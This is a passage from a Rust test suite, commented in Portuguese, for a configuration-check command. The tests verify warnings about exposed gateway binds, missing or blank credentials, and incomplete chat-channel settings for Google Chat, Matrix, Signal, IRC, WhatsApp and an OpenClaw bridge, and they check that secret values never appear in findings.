            "HOST=127.0.0.1 e o bind real; o 0.0.0.0 do arquivo nunca chega la: {findings:?}"
        );
        assert!(
            achado_de_chave_morta(&findings, "gateway.host").is_some(),
            "e o arquivo e reportado como nao lido: {findings:?}"
        );
    }

    /// `HOST=""` (ou so espaco) nao e uma escolha de bind — vale o default
    /// do clap, e o arquivo continua sendo so chave morta.
    #[test]
    fn host_env_em_branco_nao_conta_como_escolha() {
        let mut cfg = AppConfig::default();
        cfg.gateway.host = "0.0.0.0".into();
        for branco in ["", "   "] {
            let findings = validate_com_bind(&cfg, Some(branco), None);
            assert!(
                achado_de_exposicao(&findings).is_none(),
                "HOST={branco:?} nao vira origem de bind: {findings:?}"
            );
            assert!(
                achado_de_chave_morta(&findings, "gateway.host").is_some(),
                "HOST={branco:?}: o 0.0.0.0 do arquivo segue morto: {findings:?}"
            );
        }
    }

    /// A porta do achado tambem e a efetiva, e o texto nao pode fingir
    /// autoridade sobre a flag de `garra start` (outro processo) nem
    /// esconder que `garra restart` ignora as envs.
    #[test]
    fn achado_de_bind_usa_a_porta_efetiva_e_admite_a_flag() {
        let cfg = AppConfig::default();
        let findings = validate_com_bind(&cfg, Some("0.0.0.0"), Some("4000"));
        let hit = achado_de_exposicao(&findings).unwrap_or_else(|| panic!("{findings:?}"));
        assert!(
            hit.message.contains("port 4000 (from PORT)"),
            "PORT=4000 e a porta que sobe, e o achado diz de onde veio: {hit:?}"
        );
        assert!(
            hit.message.contains("--host"),
            "o achado tem de admitir que a flag ainda vence: {hit:?}"
        );
        assert!(
            hit.message.contains("restart"),
            "a flag vale para start e restart: {hit:?}"
        );
        assert!(
            achado_de_chave_morta(&findings, "gateway.port").is_some(),
            "o 3888 do arquivo, coberto por PORT=4000, e chave morta: {findings:?}"
        );
    }

    /// Chave morta e por metade: host e porta do arquivo sao reportados
    /// separadamente, e so quando diferem do que sobe.
    #[test]
    fn chave_morta_do_arquivo_e_reportada_por_metade() {
        let mut cfg = AppConfig::default();
        cfg.gateway.host = "0.0.0.0".into();
        cfg.gateway.port = 3977;

        let findings = validate_com_bind(&cfg, None, None);
        let host = achado_de_chave_morta(&findings, "gateway.host")
            .unwrap_or_else(|| panic!("host morto: {findings:?}"));
        assert!(matches!(host.severity, Severity::Warning));
        let port = achado_de_chave_morta(&findings, "gateway.port")
            .unwrap_or_else(|| panic!("porta morta: {findings:?}"));
        assert!(matches!(port.severity, Severity::Warning));
        assert!(
            port.message.contains("gateway.port=`3977`")
                && port.message.contains("resolved port 3888"),
            "a porta morta nomeia o valor do arquivo e o que sobe: {port:?}"
        );

        // Env igual ao arquivo: o que sobe coincide, nada a reportar.
        let findings = validate_com_bind(&cfg, Some("0.0.0.0"), Some("3977"));
        assert!(
            achado_de_chave_morta(&findings, "gateway.host").is_none()
                && achado_de_chave_morta(&findings, "gateway.port").is_none(),
            "arquivo igual a env nao e chave morta: {findings:?}"
        );
    }

    /// `port: 0` ja e Error; nao ganha um segundo achado como chave morta.
    #[test]
    fn porta_zero_no_arquivo_nao_duplica_como_chave_morta() {
        let mut cfg = AppConfig::default();
        cfg.gateway.port = 0;
        let findings = validate_com_bind(&cfg, None, None);
        assert!(
            findings
                .iter()
                .any(|f| f.field == "gateway.port" && matches!(f.severity, Severity::Error)),
            "port 0 continua Error: {findings:?}"
        );
        assert!(
            achado_de_chave_morta(&findings, "gateway.port").is_none(),
            "e nao vira eco como chave morta: {findings:?}"
        );
    }

    /// O classificador segue o criterio do gateway (`is_loopback()`), com
    /// as grafias que o `SocketAddr` aceita e o nome `localhost`.
    #[test]
    fn exposicao_do_host_classifica_como_o_gateway() {
        use ExposicaoDoHost::*;
        let casos = [
            ("127.0.0.1", Loopback),
            ("127.0.0.2", Loopback),
            ("::1", Loopback),
            ("[::1]", Loopback),
            ("localhost", Loopback),
            ("LOCALHOST", Loopback),
            ("  127.0.0.1  ", Loopback),
            ("0.0.0.0", TodasAsInterfaces),
            ("::", TodasAsInterfaces),
            ("[::]", TodasAsInterfaces),
            ("::0", TodasAsInterfaces),
            ("0:0:0:0:0:0:0:0", TodasAsInterfaces),
            ("192.168.1.5", NaoLoopback),
            ("10.0.0.7", NaoLoopback),
            ("2001:db8::1", NaoLoopback),
            ("gateway.internal", Indeterminada),
            ("meu-host", Indeterminada),
        ];
        for (host, esperado) in casos {
            assert_eq!(exposicao_do_host(host), esperado, "host={host:?}");
        }
    }

    /// Toda grafia de "toda interface" e todo IP fora do loopback avisam
    /// pela env; loopback e `localhost` calam; hostname vira achado
    /// proprio, porque o check nao consegue julgar.
    #[test]
    fn host_env_nao_loopback_avisa_e_hostname_e_indeterminado() {
        let cfg = AppConfig::default();
        for host in ["::", "[::]", "::0", "0:0:0:0:0:0:0:0", "0.0.0.0"] {
            let findings = validate_com_bind(&cfg, Some(host), None);
            let hit = achado_de_exposicao(&findings)
                .unwrap_or_else(|| panic!("HOST={host}: {findings:?}"));
            assert!(
                hit.message.contains("listens on every interface"),
                "HOST={host}: {hit:?}"
            );
        }
        for host in ["192.168.1.5", "10.0.0.7", "2001:db8::1"] {
            let findings = validate_com_bind(&cfg, Some(host), None);
            let hit = achado_de_exposicao(&findings)
                .unwrap_or_else(|| panic!("HOST={host}: {findings:?}"));
            assert!(
                hit.message.contains("not a loopback address"),
                "HOST={host}: {hit:?}"
            );
        }
        for host in ["127.0.0.1", "127.0.0.2", "::1", "[::1]", "localhost"] {
            let findings = validate_com_bind(&cfg, Some(host), None);
            assert!(
                achado_de_exposicao(&findings).is_none() && achado_de_hostname(&findings).is_none(),
                "HOST={host} e loopback e nao pode avisar: {findings:?}"
            );
        }
        for host in ["gateway.internal", "meu-host"] {
            let findings = validate_com_bind(&cfg, Some(host), None);
            assert!(
                achado_de_exposicao(&findings).is_none(),
                "HOST={host}: o check nao sabe se e loopback, nao pode afirmar exposicao: {findings:?}"
            );
            let hit = achado_de_hostname(&findings).unwrap_or_else(|| {
                panic!("HOST={host} tem de virar achado de indeterminado: {findings:?}")
            });
            assert!(matches!(hit.severity, Severity::Warning));
            assert!(
                hit.message.contains(&format!("HOST=`{host}`")),
                "o achado nomeia o hostname: {hit:?}"
            );
        }
    }

    /// Com api_key + TLS, nem o hostname indeterminado precisa avisar.
    #[test]
    fn hostname_indeterminado_cala_com_api_key_e_tls() {
        let mut cfg = AppConfig::default();
        cfg.gateway.api_key = Some("test-gateway-bearer".into());
        cfg.gateway.tls_cert_path = Some("/etc/garraia/tls/cert.pem".into());
        cfg.gateway.tls_key_path = Some("/etc/garraia/tls/key.pem".into());
        let findings = validate_com_bind(&cfg, Some("gateway.internal"), None);
        assert!(
            achado_de_hostname(&findings).is_none(),
            "credencial + TLS cobrem qualquer bind: {findings:?}"
        );
    }

    /// #1241: `config check` reportava pela PRESENCA do campo, entao um
    /// `api_key: "  "` — que deixa o gate de `/api/*` e do `/ws` desligado —
    /// passava calado. Falsa garantia exatamente para quem foi consultar o
    /// diagnostico antes de expor a porta.
    #[test]
    fn credencial_em_branco_conta_como_ausente_no_check() {
        for valor in [None, Some(String::new()), Some("   ".to_string())] {
            let mut cfg = AppConfig::default();
            cfg.gateway.host = "0.0.0.0".into();
            cfg.gateway.api_key = valor.clone();
            cfg.gateway.tls_cert_path = Some("/etc/garraia/tls/cert.pem".into());
            cfg.gateway.tls_key_path = Some("/etc/garraia/tls/key.pem".into());
            // Desde o #1261 o bind que expoe e o da env, nao o do arquivo.
            let findings = validate_com_bind(&cfg, Some("0.0.0.0"), None);
            let f = achado_de_exposicao(&findings)
                .unwrap_or_else(|| panic!("com {valor:?} o gate esta desligado: {findings:?}"));
            assert!(
                f.message.contains("no gateway credential is set"),
                "o finding tem que nomear a credencial ausente: {f:?}"
            );
            assert!(
                matches!(f.severity, Severity::Error),
                "TLS nao isenta: {f:?}"
            );
        }
    }

    // ─── #1261: credencial por env, opt-out e o Error que espelha o boot ──

    #[test]
    fn exposto_sem_credencial_e_error_mesmo_sem_strict() {
        let findings = validate_com_bind(&AppConfig::default(), Some("0.0.0.0"), None);
        let hit = achado_de_exposicao(&findings).unwrap_or_else(|| panic!("{findings:?}"));
        assert!(matches!(hit.severity, Severity::Error), "{hit:?}");
        for trecho in [
            " init`",
            "gateway.api_key",
            "GARRAIA_GATEWAY_API_KEY",
            "--host 127.0.0.1",
            "allow_unauthenticated_network_bind",
        ] {
            assert!(hit.message.contains(trecho), "falta {trecho}: {hit:?}");
        }
    }

    #[test]
    fn credencial_de_env_tira_o_error_de_exposicao() {
        let mut cfg = AppConfig::default();
        cfg.gateway.api_key_env = crate::auth::gateway_api_key_de(Some("da-env".into()));
        let findings = validate_com_bind(&cfg, Some("0.0.0.0"), None);
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "gateway.host" && matches!(f.severity, Severity::Error)),
            "com GARRAIA_GATEWAY_API_KEY o start sobe; o check nao pode dizer Error: {findings:?}"
        );
        // Sem TLS ainda vale o aviso de credencial em texto claro.
        let hit = achado_de_exposicao(&findings).unwrap_or_else(|| panic!("{findings:?}"));
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("TLS is disabled"), "{hit:?}");
    }

    #[test]
    fn opt_out_vira_warning_e_e_sempre_reportado() {
        let mut cfg = AppConfig::default();
        cfg.gateway.allow_unauthenticated_network_bind = true;
        let exposto = validate_com_bind(&cfg, Some("0.0.0.0"), None);
        let hit = achado_de_exposicao(&exposto).unwrap_or_else(|| panic!("{exposto:?}"));
        assert!(matches!(hit.severity, Severity::Warning), "{hit:?}");
        assert!(
            hit.message.contains("WITHOUT a gateway credential"),
            "{hit:?}"
        );

        let local = validate_com_bind(&cfg, None, None);
        let opt = local
            .iter()
            .find(|f| f.field == "gateway.allow_unauthenticated_network_bind")
            .unwrap_or_else(|| panic!("o opt-out e dito mesmo em loopback: {local:?}"));
        assert!(matches!(opt.severity, Severity::Warning));
    }

    #[test]
    fn env_e_arquivo_com_credenciais_diferentes_avisam_sem_mostrar_valor() {
        let mut cfg = AppConfig::default();
        cfg.gateway.api_key = Some("valor-do-arquivo-1261".into());
        cfg.gateway.api_key_env = crate::auth::gateway_api_key_de(Some("valor-da-env-1261".into()));
        let findings = validate_com_bind(&cfg, None, None);
        let hit = findings
            .iter()
            .find(|f| f.field == "gateway.api_key")
            .unwrap_or_else(|| panic!("{findings:?}"));
        assert!(matches!(hit.severity, Severity::Warning));
        let tudo = format!("{findings:?}");
        assert!(!tudo.contains("valor-do-arquivo-1261") && !tudo.contains("valor-da-env-1261"));

        // Iguais: nada a dizer.
        cfg.gateway.api_key_env =
            crate::auth::gateway_api_key_de(Some("valor-do-arquivo-1261".into()));
        let findings = validate_com_bind(&cfg, None, None);
        assert!(
            !findings.iter().any(|f| f.field == "gateway.api_key"),
            "{findings:?}"
        );
    }

    /// `run_check` le `GARRAIA_GATEWAY_API_KEY` por conta propria (a config
    /// do check vem sem env) e a reporta so por presenca.
    #[test]
    fn run_check_ve_a_credencial_de_env_so_por_presenca() {
        let dir = std::env::temp_dir().join(format!(
            "garraia-check-1261-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        std::fs::create_dir_all(&dir).expect("dir");
        let loader = ConfigLoader::with_dir(&dir);
        let cfg = AppConfig::default();

        let (check_com, check_sem) = com_bind_env(Some("0.0.0.0"), None, || {
            struct Restaura(Option<std::ffi::OsString>);
            impl Drop for Restaura {
                fn drop(&mut self) {
                    // SAFETY: ENV_TEST_LOCK held by com_bind_env.
                    unsafe {
                        match self.0.take() {
                            Some(v) => std::env::set_var(GATEWAY_API_KEY_ENV, v),
                            None => std::env::remove_var(GATEWAY_API_KEY_ENV),
                        }
                    }
                }
            }
            let _r = Restaura(std::env::var_os(GATEWAY_API_KEY_ENV));
            // SAFETY: ENV_TEST_LOCK held by com_bind_env.
            unsafe { std::env::set_var(GATEWAY_API_KEY_ENV, "segredo-env-check-1261") };
            let com = run_check(&loader, &cfg);
            // SAFETY: idem.
            unsafe { std::env::remove_var(GATEWAY_API_KEY_ENV) };
            let sem = run_check(&loader, &cfg);
            (com, sem)
        });
        let _ = std::fs::remove_dir_all(&dir);

        assert!(check_com.summary.gateway_api_key_set);
        assert!(
            check_com
                .source
                .env_vars_detected
                .iter()
                .any(|v| v == GATEWAY_API_KEY_ENV)
        );
        assert!(
            !check_com
                .findings
                .iter()
                .any(|f| f.field == "gateway.host" && matches!(f.severity, Severity::Error))
        );
        let json = serde_json::to_string(&check_com).expect("json");
        assert!(!json.contains("segredo-env-check-1261"), "{json}");

        assert!(!check_sem.summary.gateway_api_key_set);
        assert!(check_sem.has_errors(), "sem env o bind exposto e Error");
    }

    // ─── #1050: as duas credenciais do canal Google Chat ──────────────────

    fn cfg_google_chat(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "gc".into(),
            crate::model::ChannelConfig {
                channel_type: "google_chat".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    fn mensagens_de_gc(cfg: &AppConfig) -> Vec<String> {
        achados_de(cfg, "channels.gc")
            .into_iter()
            .map(|f| f.message)
            .collect()
    }

    #[test]
    fn google_chat_sem_credencial_nenhuma_avisa_das_duas() {
        let msgs = mensagens_de_gc(&cfg_google_chat(Some(true), serde_json::json!({})));
        assert!(
            msgs.iter().any(|m| m.contains("audience")),
            "esperava aviso de audience: {msgs:?}"
        );
        assert!(
            msgs.iter().any(|m| m.contains("service_account_token")),
            "esperava aviso de service_account_token: {msgs:?}"
        );
    }

    /// O aviso da `audience` tem de dizer a consequencia real: o canal e
    /// recusado, e o motivo e que sem ela o token de **outra app** passaria.
    /// Um aviso generico de "falta credencial" nao explicaria por que este
    /// campo, que parece burocratico, e o que sustenta a autenticacao.
    #[test]
    fn o_aviso_da_audience_explica_o_token_de_outra_app() {
        let msgs = mensagens_de_gc(&cfg_google_chat(
            Some(true),
            serde_json::json!({"service_account_token": "tok"}),
        ));
        assert_eq!(msgs.len(), 1, "so a audience deveria faltar: {msgs:?}");
        assert!(
            msgs[0].contains("REFUSED") && msgs[0].contains("other Google Chat app"),
            "o aviso tem de explicar o que se perde: {}",
            msgs[0]
        );
    }

    /// Sem o token o canal recebe e nao responde — falha diferente da
    /// `audience`, e a mensagem tem de distinguir.
    #[test]
    fn o_aviso_do_token_diz_que_o_canal_nao_responde() {
        let msgs = mensagens_de_gc(&cfg_google_chat(
            Some(true),
            serde_json::json!({"audience": "1234567890"}),
        ));
        assert_eq!(msgs.len(), 1, "so o token deveria faltar: {msgs:?}");
        assert!(
            msgs[0].contains("never answer"),
            "o aviso tem de dizer que o canal fica mudo: {}",
            msgs[0]
        );
    }

    #[test]
    fn google_chat_completo_nao_avisa() {
        let msgs = mensagens_de_gc(&cfg_google_chat(
            Some(true),
            serde_json::json!({"audience": "1234567890", "service_account_token": "tok"}),
        ));
        assert!(
            msgs.is_empty(),
            "canal completo nao deveria avisar: {msgs:?}"
        );
    }

    /// Espaco em branco conta como ausente — a mesma regra que
    /// `GoogleChatChannel::new` usa. Se o check aceitasse `"   "`, ele diria
    /// "ok" para exatamente a config que o boot recusa.
    #[test]
    fn google_chat_com_audience_em_branco_conta_como_ausente() {
        let msgs = mensagens_de_gc(&cfg_google_chat(
            Some(true),
            serde_json::json!({"audience": "   ", "service_account_token": "tok"}),
        ));
        assert!(
            msgs.iter().any(|m| m.contains("audience")),
            "audience em branco deveria avisar: {msgs:?}"
        );
    }

    #[test]
    fn google_chat_desabilitado_nao_avisa() {
        let msgs = mensagens_de_gc(&cfg_google_chat(Some(false), serde_json::json!({})));
        assert!(msgs.is_empty(), "canal desabilitado nao avisa: {msgs:?}");
    }

    // ─── #1050: o Matrix precisa de token E de homeserver ─────────────────

    fn cfg_matrix(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "mx".into(),
            crate::model::ChannelConfig {
                channel_type: "matrix".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    /// Antes deste braco, a falta de `access_token` no Matrix nao tinha env
    /// var para nomear e o canal saia do check em silencio.
    #[test]
    fn matrix_sem_token_avisa_nomeando_a_env() {
        let findings = validate(&cfg_matrix(
            Some(true),
            serde_json::json!({"homeserver_url": "https://matrix.exemplo"}),
        ));
        assert!(
            findings
                .iter()
                .any(|f| f.field == "channels.mx" && f.message.contains("MATRIX_ACCESS_TOKEN")),
            "esperava aviso de token: {findings:?}"
        );
    }

    /// O `homeserver_url` nao e credencial, entao a checagem generica nao o
    /// alcanca — e sem ele o canal e pulado no boot.
    #[test]
    fn matrix_sem_homeserver_avisa() {
        let findings = validate(&cfg_matrix(
            Some(true),
            serde_json::json!({"access_token": "syt_fake"}),
        ));
        assert!(
            findings
                .iter()
                .any(|f| f.field == "channels.mx" && f.message.contains("homeserver_url")),
            "esperava aviso de homeserver_url: {findings:?}"
        );
    }

    #[test]
    fn matrix_completo_nao_avisa() {
        let findings = validate(&cfg_matrix(
            Some(true),
            serde_json::json!({
                "homeserver_url": "https://matrix.exemplo",
                "access_token": "syt_fake",
            }),
        ));
        assert!(
            findings.iter().all(|f| f.field != "channels.mx"),
            "canal completo nao deveria gerar achado: {findings:?}"
        );
    }

    #[test]
    fn matrix_desligado_fica_calado() {
        let findings = validate(&cfg_matrix(Some(false), serde_json::json!({})));
        assert!(
            findings.iter().all(|f| f.field != "channels.mx"),
            "canal desligado nao deveria gerar achado: {findings:?}"
        );
    }

    // ─── #1050: os dois `enabled` do bridge OpenClaw ──────────────────────

    fn cfg_openclaw(enabled_fora: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "oc".into(),
            crate::model::ChannelConfig {
                channel_type: "openclaw".into(),
                enabled: enabled_fora,
                settings,
            },
        );
        cfg
    }

    /// A armadilha: ligar o canal e esquecer o `enabled` de dentro deixa o
    /// bridge desligado sem uma linha de explicacao. Antes deste aviso, o
    /// unico sintoma era `/api/openclaw/status` respondendo "nao configurado"
    /// numa secao que o operador escreveu e leu como ligada.
    #[test]
    fn openclaw_ligado_por_fora_e_desligado_por_dentro_avisa() {
        let findings = validate(&cfg_openclaw(Some(true), serde_json::json!({})));
        assert!(
            findings.iter().any(|f| f.severity == Severity::Warning
                && f.field == "channels.oc"
                && f.message.contains("two independent switches")),
            "esperava aviso sobre os dois enabled: {findings:?}"
        );

        let findings = validate(&cfg_openclaw(
            Some(true),
            serde_json::json!({"enabled": false}),
        ));
        assert!(
            findings.iter().any(|f| f.field == "channels.oc"),
            "esperava aviso com enabled=false por dentro: {findings:?}"
        );
    }

    #[test]
    fn openclaw_ligado_dos_dois_lados_nao_avisa() {
        let findings = validate(&cfg_openclaw(
            Some(true),
            serde_json::json!({"enabled": true}),
        ));
        assert!(
            findings.iter().all(|f| !f.field.starts_with("channels.oc")),
            "bridge bem configurado nao deveria gerar achado: {findings:?}"
        );
    }

    /// Desligado por fora e desligado: nao ha nada a avisar, como em qualquer
    /// outro canal.
    #[test]
    fn openclaw_desligado_por_fora_fica_calado() {
        let findings = validate(&cfg_openclaw(Some(false), serde_json::json!({})));
        assert!(
            findings.iter().all(|f| !f.field.starts_with("channels.oc")),
            "canal desligado nao deveria gerar achado: {findings:?}"
        );
    }

    /// O cliente reconecta para sempre e so aparece como "disconnected", entao
    /// uma URL que nao e WebSocket e um erro silencioso — o tipo que este
    /// comando existe para nomear.
    #[test]
    fn openclaw_com_ws_url_que_nao_e_websocket_avisa() {
        let findings = validate(&cfg_openclaw(
            Some(true),
            serde_json::json!({"enabled": true, "ws_url": "http://127.0.0.1:18789"}),
        ));
        assert!(
            findings
                .iter()
                .any(|f| f.field == "channels.oc.settings.ws_url"
                    && f.message.contains("not a WebSocket URL")),
            "esperava aviso sobre ws_url: {findings:?}"
        );

        for boa in ["ws://127.0.0.1:18789", "wss://openclaw.exemplo:443"] {
            let findings = validate(&cfg_openclaw(
                Some(true),
                serde_json::json!({"enabled": true, "ws_url": boa}),
            ));
            assert!(
                findings
                    .iter()
                    .all(|f| f.field != "channels.oc.settings.ws_url"),
                "{boa} nao deveria avisar: {findings:?}"
            );
        }
    }

    // ─── #1050: o Signal nao passa pela checagem de token ─────────────────

    fn cfg_signal(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "sig".into(),
            crate::model::ChannelConfig {
                channel_type: "signal".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    /// A checagem generica procura `bot_token`/`access_token`/`app_token`, que
    /// o Signal nao tem — a credencial dele e o numero ja registrado no
    /// daemon. Sem esta validacao propria, um canal Signal pela metade sairia
    /// do `config check` sem um unico achado e seria pulado no boot com um
    /// `warn!` que so aparece no log.
    #[test]
    fn signal_sem_url_ou_numero_avisa() {
        let findings = validate(&cfg_signal(Some(true), serde_json::json!({})));
        let msgs: Vec<&str> = findings
            .iter()
            .filter(|f| f.field == "channels.sig")
            .map(|f| f.message.as_str())
            .collect();
        assert!(
            msgs.iter().any(|m| m.contains("signal_cli_url")),
            "esperava aviso de signal_cli_url: {findings:?}"
        );
        assert!(
            msgs.iter().any(|m| m.contains("phone_number")),
            "esperava aviso de phone_number: {findings:?}"
        );
    }

    #[test]
    fn signal_completo_nao_avisa() {
        let findings = validate(&cfg_signal(
            Some(true),
            serde_json::json!({
                "signal_cli_url": "http://127.0.0.1:8080",
                "phone_number": "+15550100",
            }),
        ));
        assert!(
            findings.iter().all(|f| f.field != "channels.sig"),
            "canal completo nao deveria gerar achado: {findings:?}"
        );
    }

    /// String vazia e o mesmo que ausente — senao `signal_cli_url = ""` no
    /// TOML passaria pelo check e falharia so no boot.
    #[test]
    fn signal_com_campo_em_branco_conta_como_ausente() {
        let findings = validate(&cfg_signal(
            Some(true),
            serde_json::json!({"signal_cli_url": "   ", "phone_number": "+15550100"}),
        ));
        assert!(
            findings
                .iter()
                .any(|f| f.field == "channels.sig" && f.message.contains("signal_cli_url")),
            "esperava aviso com url em branco: {findings:?}"
        );
    }

    #[test]
    fn signal_desligado_fica_calado() {
        let findings = validate(&cfg_signal(Some(false), serde_json::json!({})));
        assert!(
            findings.iter().all(|f| f.field != "channels.sig"),
            "canal desligado nao deveria gerar achado: {findings:?}"
        );
    }

    // ─── #1050: o IRC nao tem token, e tem armadilha de porta ─────────────

    fn cfg_irc(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "irc1".into(),
            crate::model::ChannelConfig {
                channel_type: "irc".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    /// Sem servidor e sem sala o canal e pulado no boot. A checagem generica
    /// procura token, que o IRC nao tem, entao sem esta validacao propria o
    /// canal sairia do check sem um unico achado.
    #[test]
    fn irc_sem_servidor_ou_sala_avisa() {
        let findings = validate(&cfg_irc(Some(true), serde_json::json!({})));
        let msgs: Vec<&str> = findings
            .iter()
            .filter(|f| f.field == "channels.irc1")
            .map(|f| f.message.as_str())
            .collect();
        assert!(
            msgs.iter().any(|m| m.contains("IRC_SERVER")),
            "esperava aviso de server: {findings:?}"
        );
        assert!(
            msgs.iter().any(|m| m.contains("joins no channels")),
            "esperava aviso de sala: {findings:?}"
        );
    }

    /// Lista de salas vazia conta como ausente — `channels = []` no TOML
    /// passaria pelo check e o canal seria pulado no boot.
    #[test]
    fn irc_com_lista_de_salas_vazia_avisa() {
        let findings = validate(&cfg_irc(
            Some(true),
            serde_json::json!({"server": "irc.libera.chat", "channels": []}),
        ));
        assert!(
            findings
                .iter()
                .any(|f| f.field == "channels.irc1" && f.message.contains("joins no channels")),
            "esperava aviso de sala vazia: {findings:?}"
        );
    }

    /// A armadilha: o default do `IrcConfig` e 6667, a porta em claro. Uma
    /// porta escrita a mao em desacordo com o `use_tls` e do operador, e vale
    /// nomear antes que ele descubra por tcpdump.
    #[test]
    fn irc_com_tls_na_porta_em_claro_avisa() {
        let findings = validate(&cfg_irc(
            Some(true),
            serde_json::json!({
                "server": "irc.libera.chat",
                "channels": ["#garraia"],
                "use_tls": true,
                "port": 6667,
            }),
        ));
        assert!(
            findings.iter().any(
                |f| f.field == "channels.irc1.settings.port" && f.message.contains("cleartext")
            ),
            "esperava aviso de porta: {findings:?}"
        );

        // 6697 com TLS, e 6667 sem TLS, nao avisam.
        for (tls, porta) in [(true, 6697), (false, 6667)] {
            let findings = validate(&cfg_irc(
                Some(true),
                serde_json::json!({
                    "server": "irc.libera.chat",
                    "channels": ["#garraia"],
                    "use_tls": tls,
                    "port": porta,
                }),
            ));
            assert!(
                findings
                    .iter()
                    .all(|f| f.field != "channels.irc1.settings.port"),
                "tls={tls} porta={porta} nao deveria avisar: {findings:?}"
            );
        }
    }

    #[test]
    fn irc_completo_nao_avisa() {
        let findings = validate(&cfg_irc(
            Some(true),
            serde_json::json!({"server": "irc.libera.chat", "channels": ["#garraia"]}),
        ));
        assert!(
            findings
                .iter()
                .all(|f| !f.field.starts_with("channels.irc1")),
            "canal completo nao deveria gerar achado: {findings:?}"
        );
    }

    #[test]
    fn irc_desligado_fica_calado() {
        let findings = validate(&cfg_irc(Some(false), serde_json::json!({})));
        assert!(
            findings
                .iter()
                .all(|f| !f.field.starts_with("channels.irc1")),
            "canal desligado nao deveria gerar achado: {findings:?}"
        );
    }

    fn cfg_whatsapp(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "wa".into(),
            crate::model::ChannelConfig {
                channel_type: "whatsapp".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

    fn mensagens_de_whatsapp(cfg: &AppConfig) -> Vec<String> {
        achados_de(cfg, "channels.wa")
            .into_iter()
            .map(|f| f.message)
            .collect()
    }

    /// #1070: a checagem generica encontra `access_token` e da o canal por
    /// bom. O `app_secret` — que e o que separa um webhook da Meta de um
    /// POST forjado — nao era procurado por ninguem.
    #[test]
    fn whatsapp_com_access_token_mas_sem_app_secret_ainda_avisa() {
        let msgs = mensagens_de_whatsapp(&cfg_whatsapp(
            Some(true),
            serde_json::json!({"access_token": "tok", "phone_number_id": "123"}),
        ));
        assert_eq!(msgs.len(), 1, "so o app_secret deveria faltar: {msgs:?}");
        assert!(
            msgs[0].contains("app_secret"),
            "esperava aviso de app_secret: {msgs:?}"
        );
    }

    /// O aviso diz a consequencia certa: o canal e **recusado** no boot
    /// (#1070), nao apenas pulado — e por que.
    #[test]
    fn o_aviso_do_app_secret_diz_que_o_canal_e_recusado() {
        let msgs = mensagens_de_whatsapp(&cfg_whatsapp(
            Some(true),
            serde_json::json!({"phone_number_id": "123"}),
        ));
        let aviso = msgs
            .iter()
            .find(|m| m.contains("app_secret"))
            .expect("aviso de app_secret");
        assert!(
            aviso.contains("REFUSED") && aviso.contains("forged"),
            "o aviso tem de explicar o que se perde: {aviso}"
        );
    }

    #[test]
    fn whatsapp_completo_nao_avisa() {
        let msgs = mensagens_de_whatsapp(&cfg_whatsapp(
            Some(true),
            serde_json::json!({
                "access_token": "tok",
                "phone_number_id": "123",
                "app_secret": "segredo",
            }),
        ));
        assert!(
            msgs.is_empty(),
            "config completa nao deveria avisar: {msgs:?}"
        );
    }

    #[test]
    fn whatsapp_desabilitado_nao_avisa() {
        let msgs = mensagens_de_whatsapp(&cfg_whatsapp(Some(false), serde_json::json!({})));
        assert!(msgs.is_empty(), "canal desligado nao avisa: {msgs:?}");
    }

    /// `enabled` ausente e o caso mais comum: o operador escreve o canal no
    /// TOML e nao escreve `enabled`. A condicao de pulo e
    /// `enabled == Some(false)`, entao `None` e tratado como ligado — mas
    /// sem teste esse invariante regride em silencio e o canal mais comum
    /// deixa de ser checado.
    #[test]
    fn whatsapp_sem_enabled_e_tratado_como_ligado() {
        let msgs = mensagens_de_whatsapp(&cfg_whatsapp(None, serde_json::json!({})));
        assert!(
            msgs.iter().any(|m| m.contains("app_secret")),
            "canal sem `enabled` deve ser checado: {msgs:?}"
        );
    }

    /// Nenhum achado do WhatsApp pode carregar o valor de um segredo — so a
    /// presenca. Regra 6 do `CLAUDE.md`.
    #[test]
    fn achado_de_whatsapp_nunca_carrega_o_valor_do_segredo() {
        let cfg = cfg_whatsapp(
            Some(true),
            serde_json::json!({"app_secret": "valor-ultrassecreto"}),
        );
        for m in mensagens_de_whatsapp(&cfg) {
            assert!(
                !m.contains("valor-ultrassecreto"),
                "achado carregando o segredo: {m}"
            );
        }
    }

    fn cfg_line(enabled: Option<bool>, settings: serde_json::Value) -> AppConfig {
        let mut cfg = AppConfig::default();
        let settings: HashMap<String, serde_json::Value> = match settings {
            serde_json::Value::Object(m) => m.into_iter().collect(),
            _ => HashMap::new(),
        };
        cfg.channels.insert(
            "ln".into(),
            crate::model::ChannelConfig {
                channel_type: "line".into(),
                enabled,
                settings,
            },
        );
        cfg
    }

